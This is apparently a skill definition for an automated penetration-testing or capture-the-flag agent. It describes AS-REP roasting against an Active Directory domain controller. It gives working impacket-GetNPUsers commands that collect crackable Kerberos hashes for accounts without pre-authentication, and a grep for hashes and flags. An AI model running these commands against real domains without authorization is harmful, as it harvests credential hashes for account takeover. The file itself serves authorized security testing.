---
id: gap-active-directory-asrep-roast
name: AS-REP roast
description: Find accounts without Kerberos pre-authentication and request crackable AS-REP hashes.
category: active-directory
triggers: [asrep, as-rep, preauth, kerberos]
tools: [impacket-GetNPUsers, hashcat]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 86
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# AS-REP roast

Set `AD_DOMAIN`, `AD_USERS` (a username file), and use an authorized DC at
`{target}`.

## Steps

### 1. Enumerate no-preauth accounts

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USERS:?set AD_USERS}"
impacket-GetNPUsers "$AD_DOMAIN/" -dc-ip "{target}" \
  -usersfile "$AD_USERS" -no-pass -format hashcat \
  -outputfile "{workspace}/asrep.txt" 2>&1 | tail -80
```

### 2. Scan hashes

```bash
grep -aE '\$krb5asrep\$|flag\{' "{workspace}/asrep.txt" 2>/dev/null | head -40
```

## Expected

A `$krb5asrep$` hash for an account with pre-authentication disabled.
